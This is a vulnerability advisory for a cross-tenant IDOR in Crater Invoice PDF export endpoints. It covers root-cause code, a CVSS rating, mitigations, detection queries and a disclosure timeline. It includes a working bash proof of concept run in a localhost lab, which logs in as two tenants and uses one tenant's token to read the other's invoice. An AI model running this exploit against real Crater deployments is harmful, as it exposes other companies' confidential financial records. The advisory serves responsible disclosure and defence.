# Security Advisory: Insecure Direct Object Reference (IDOR) in PDF Export — Cross-Tenant Document Access

> **Identifier:** Pending CVE assignment (Internal: F-010)
> **Publication Date:** 29/10/2026
> **Last Updated:** 29/10/2026
> **Severity:** High
> **CVSS:** 7.5 — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
> **CWE:** CWE-639: Authorization Bypass Through User-Controlled Key
> **Status:** Unpatched

---

## 1. Executive Summary

Crater Invoice (≤ 6.0.6) exposes invoice, estimate, and payment PDF documents through endpoints protected only by a per-document `unique_hash`. Any authenticated user who obtains a document hash from another tenant can access the full PDF of that document. No ownership or company-scope check is performed in the PDF handler. An attacker authenticated in one company can therefore read confidential financial documents belonging to any other company on the same Crater instance.

---

## 2. Affected Products

| Product / Component | Affected Versions | Fixed Version | Status |
|---|---|---|---|
| Crater Invoice | ≤ 6.0.6 | None | Affected |
| Component: InvoicePdfController, EstimatePdfController, PaymentPdfController | tag 6.0.6 / commit 05d5ce26 | None | Affected |

- **Repository / Ecosystem:** https://github.com/crater-invoice-inc/crater
- **Evaluated stack:** PHP 8.1, Laravel 8.x, Apache 2.4, MariaDB 10.6, Debian (Docker)

### Unaffected Products

- Versions > 6.0.6 not evaluated.
- Single-tenant installations (only one company) are not exposed to cross-tenant leakage.

---

## 3. Vulnerability Description

The routes `/invoices/pdf/{invoice:unique_hash}`, `/estimates/pdf/{estimate:unique_hash}`, and `/payments/pdf/{payment:unique_hash}` are protected by the `pdf-auth` middleware only. This middleware verifies that the request carries a valid authentication token but does not verify that the authenticated user belongs to the company that owns the document. The PDF controller calls `getGeneratedPDFOrStream()` directly without calling `authorize()` or comparing `$invoice->company_id` with the authenticated user's active company.

**Root cause:**

```php
// app/Http/Controllers/V1/PDF/InvoicePdfController.php
public function __invoke(Request $request, Invoice $invoice)
{
    // No policy check — no company scope verification
    return $invoice->getGeneratedPDFOrStream($request);
}
```

```php
// app/Http/Middleware/PdfMiddleware.php
// Only checks that a token exists; does NOT verify company ownership
public function handle($request, Closure $next)
{
    // ... token validation ...
    return $next($request);
}
```

The `unique_hash` is used as a secret (security-through-obscurity), not as an authorization mechanism.

### Necessary Conditions

- **Authentication:** Low privileges (any authenticated user or customer in any company)
- **User interaction:** None
- **Attack vector:** Network
- **Preconditions:** Attacker must obtain the `unique_hash` of a document from another tenant (e.g., via phishing, log exposure, or CORS leak)

---

## 4. Impact

Any authenticated user who obtains a document hash can access the full PDF of that document regardless of which company owns it.

- **Confidentiality — High:** complete financial documents (invoices, estimates, payments) from other tenants are exposed, including customer names, amounts, tax details, and payment records
- **Integrity — None:** read-only access
- **Availability — None:** no service disruption

---

## 5. Classification

### CVSS

- **Score:** 7.5
- **Severity:** High
- **Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`

| Metric | Value |
|---|---|
| Attack Vector (AV) | Network |
| Attack Complexity (AC) | Low |
| Privileges Required (PR) | Low |
| User Interaction (UI) | None |
| Scope (S) | Unchanged |
| Confidentiality (C) | High |
| Integrity (I) | None |
| Availability (A) | None |

### CWE

- CWE-639: Authorization Bypass Through User-Controlled Key
- CWE-285: Improper Authorization

### CAPEC

- CAPEC-122: Privilege Abuse

---

## 6. Exploitation Scenario

1. Attacker authenticates as a legitimate user in Company A (any role with API access).
2. Attacker obtains the `unique_hash` of an invoice belonging to Company B (e.g., via a shared link, log exposure, or CORS misconfiguration).
3. Attacker sends `GET /invoices/pdf/{hash_from_company_B}?preview=1` with their own valid token.
4. Crater returns HTTP 200 with the full PDF of the Company B invoice — no company ownership check is performed.
5. Attacker reads confidential financial data (customer names, amounts, tax, payment status) of Company B.

---

## 7. Technical Evidence

### Affected Component

```text
File(s): app/Http/Controllers/V1/PDF/InvoicePdfController.php
         app/Http/Controllers/V1/PDF/EstimatePdfController.php
         app/Http/Controllers/V1/PDF/PaymentPdfController.php
         app/Http/Middleware/PdfMiddleware.php
Parameter(s): unique_hash (route parameter)
Method: GET · Authentication: pdf-auth (token only, no company scope)
```

### Example Request — Tenant1 token accessing Tenant2 document

```http
GET /invoices/pdf/TENANT2_UNIQUE_HASH?preview=1 HTTP/1.1
Host: 127.0.0.1:18080
Authorization: Bearer <tenant1_sanctum_token>
Accept: text/html
```

### Observed Response

```text
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

... full invoice PDF/HTML of Tenant2 including TENANT2_MARKER ...
```

### Result

Reproduced in authorized lab (`http://127.0.0.1:18080`), tag 6.0.6 / commit `05d5ce26`. A Sanctum token belonging to Tenant1 (company_id=1) was used to access an invoice created under Tenant2 (company_id=2, different owner). HTTP 200 was returned with the Tenant2 document contents including the synthetic marker. Both records were removed after testing.

**Evidence:** `poc/evidence/F-004-F-010-live/README.md`

---

## 8. Proof of Concept

The PoC below is for authorized environments only and requires two companies with separate owners in the same Crater instance.

```bash
#!/bin/bash
# Target: Crater Invoice <= 6.0.6
# Vulnerability: IDOR/BAC in PDF Export (CWE-639)
# Test environment: localhost only
# Date: 2026-10-29
# Impact: Authenticated user reads PDF documents from a different tenant

BASE="http://127.0.0.1:18080"
MARKER="TENANT2_PDF_MARKER_$(date +%s)"

# --- Setup: two tenants must exist ---
# Tenant1: admin@craterapp.com  company_id=1
# Tenant2: owner2@craterapp.com company_id=4

# Step 1: authenticate as Tenant2 owner
TOKEN2=$(curl -s -X POST "$BASE/api/v1/auth/login" \
  -H "Content-Type: application/json" -H "Accept: application/json" \
  -d '{"username":"owner2@craterapp.com","password":"crater@123","device_name":"idor-poc-t2"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[*] Token Tenant2: ${TOKEN2:0:20}..."

# Step 2: Tenant2 creates an invoice with a unique marker in notes
RESP=$(curl -s -X POST "$BASE/api/v1/invoices" \
  -H "Content-Type: application/json" -H "Accept: application/json" \
  -H "Authorization: Bearer $TOKEN2" -H "company: 4" \
  -d "{
    \"invoice_date\": \"2026-10-29\",
    \"due_date\": \"2026-11-29\",
    \"invoice_number\": \"INV-IDOR-T2\",
    \"status\": \"DRAFT\",
    \"paid_status\": \"UNPAID\",
    \"sub_total\": 0, \"total\": 0, \"due_amount\": 0,
    \"discount_type\": \"fixed\", \"discount\": \"0\",
    \"discount_val\": 0, \"tax\": 0,
    \"notes\": \"$MARKER\",
    \"items\": []
  }")

HASH_T2=$(echo "$RESP" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('data',{}).get('unique_hash',''))" 2>/dev/null)
INV_ID_T2=$(echo "$RESP" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('data',{}).get('id',''))" 2>/dev/null)
echo "[*] Tenant2 invoice id=$INV_ID_T2 hash=$HASH_T2"

# Step 3: authenticate as Tenant1 (different company, should NOT access Tenant2 docs)
TOKEN1=$(curl -s -X POST "$BASE/api/v1/auth/login" \
  -H "Content-Type: application/json" -H "Accept: application/json" \
  -d '{"username":"admin@craterapp.com","password":"crater@123","device_name":"idor-poc-t1"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[*] Token Tenant1: ${TOKEN1:0:20}..."

# Step 4: Tenant1 token accesses Tenant2 document hash
PREVIEW=$(curl -s -w "\n%{http_code}" \
  "$BASE/invoices/pdf/$HASH_T2?preview=1" \
  -H "Accept: text/html" \
  -H "Authorization: Bearer $TOKEN1")

HTTP_CODE=$(echo "$PREVIEW" | tail -1)
BODY=$(echo "$PREVIEW" | head -n -1)

echo "[*] HTTP response: $HTTP_CODE"

if echo "$BODY" | grep -q "$MARKER"; then
  echo "[VULNERABLE] Tenant1 token accessed Tenant2 invoice — marker found"
else
  echo "[NOT VULNERABLE] Marker not found in response"
fi

# Step 5: cleanup
curl -s -X DELETE "$BASE/api/v1/invoices/$INV_ID_T2" \
  -H "Accept: application/json" -H "Authorization: Bearer $TOKEN2" -H "company: 4" > /dev/null
echo "[*] Test invoice removed."
```

### Expected Result

```text
[*] HTTP response: 200
[VULNERABLE] Tenant1 token accessed Tenant2 invoice — marker found
```

### PoC Limitations

- Does not cause service disruption.
- Uses synthetic invoices with test data only; no real documents are accessed.
- Synthetic invoices are deleted after the test.
- Does not automate mass enumeration.

---

## 9. Reproduction Steps

1. Start an authorized local instance of Crater ≤ 6.0.6 with two companies and two owner accounts.
2. As Tenant2 owner, create an invoice with a unique marker string in the `notes` field.
3. Note the `unique_hash` of the created invoice.
4. As Tenant1 owner, send `GET /invoices/pdf/{tenant2_hash}?preview=1` with the Tenant1 Sanctum token.
5. Observe HTTP 200 and the presence of the Tenant2 marker in the response body.
6. Expected safe behavior: HTTP 403 or content validation against the authenticated user's company.

---

## 10. Mitigation

Until an official fix is available:

- Add a company-scope check in each PDF controller before streaming:
  ```php
  if ($invoice->company_id !== $request->header('company')) {
      abort(403);
  }
  ```
- Apply an authorization policy via `$this->authorize('view', $invoice)` with a policy that checks company ownership.
- Restrict the `pdf-auth` middleware to also validate that the document belongs to the authenticated user's company.

> Mitigations reduce risk but may not completely eliminate the vulnerability.

---

## 11. Fix

**No official fix as of 2026-10-29.**

### Recommended Change to Vendor

```php
// app/Http/Controllers/V1/PDF/InvoicePdfController.php
public function __invoke(Request $request, Invoice $invoice)
{
    // Add: verify company ownership
    if ($invoice->company_id !== (int) $request->header('company')) {
        abort(403, 'Unauthorized');
    }
    return $invoice->getGeneratedPDFOrStream($request);
}
```

Apply the same pattern to `EstimatePdfController` and `PaymentPdfController`. Alternatively, create an `InvoicePolicy::view()` method and call `$this->authorize('view', $invoice)`.

---

## 12. Detection and Indicators

Possible exploitation indicators:

- Requests to `/invoices/pdf/`, `/estimates/pdf/`, or `/payments/pdf/` where the token's company does not match the document's `company_id`.
- Bulk sequential or parallel requests to PDF endpoints from a single token.

### Example Log Search

```text
# Laravel telescope / access log pattern
grep -E "GET /invoices/pdf/|GET /estimates/pdf/|GET /payments/pdf/" storage/logs/laravel*.log

# Database: cross-company access
SELECT i.id, i.company_id, i.unique_hash
FROM invoices i
WHERE i.company_id != <expected_company_id>;
```

---

## 13. Disclosure Timeline

| Date | Event |
|---|---|
| 27/10/2026 | Vulnerability identified (static analysis) |
| 27/10/2026 | Confirmed in authorized environment (tag 6.0.6, two-tenant lab) |
| 29/10/2026 | Advisory prepared |
| 04/11/2026 | Vendor notified — email sent to security@craterapp.com |
| pending | CVE requested or reserved |
| pending | Fix made available |
| pending | Advisory published |

---

## 14. Vendor Communication

- **Vendor / Maintainer:** crater-invoice-inc
- **Channel used:** Private GitHub Security Advisory (pending)
- **Date of first notification:** pending
- **Response status:** Awaiting response

---

## 15. Credits

- **Researcher:** vinniboy021
- **Organization:** Independent
- **Contact:** vinniboy021@gmail.com

---

## 16. References

- [CWE-639](https://cwe.mitre.org/data/definitions/639.html)
- [CWE-285](https://cwe.mitre.org/data/definitions/285.html)
- [CVSS 3.1 Calculator](https://www.first.org/cvss/calculator/3.1)
- [Product repository](https://github.com/vinniboy021-blip/crater)

---

## 17. Revision History

| Version | Date | Change |
|---|---|---|
| 1.0 | 29/10/2026 | Initial draft |

---

## 18. Legal Notice

This advisory is published for educational, defensive, and security improvement purposes. The information was obtained in an authorized environment and disclosed responsibly. The author does not encourage unauthorized access, service disruption, privacy violations, or any illegal activity.

---

## 19. Contact

- **Email:** vinniboy021@gmail.com
- **Repository:** https://github.com/vinniboy021-blip/Advisory
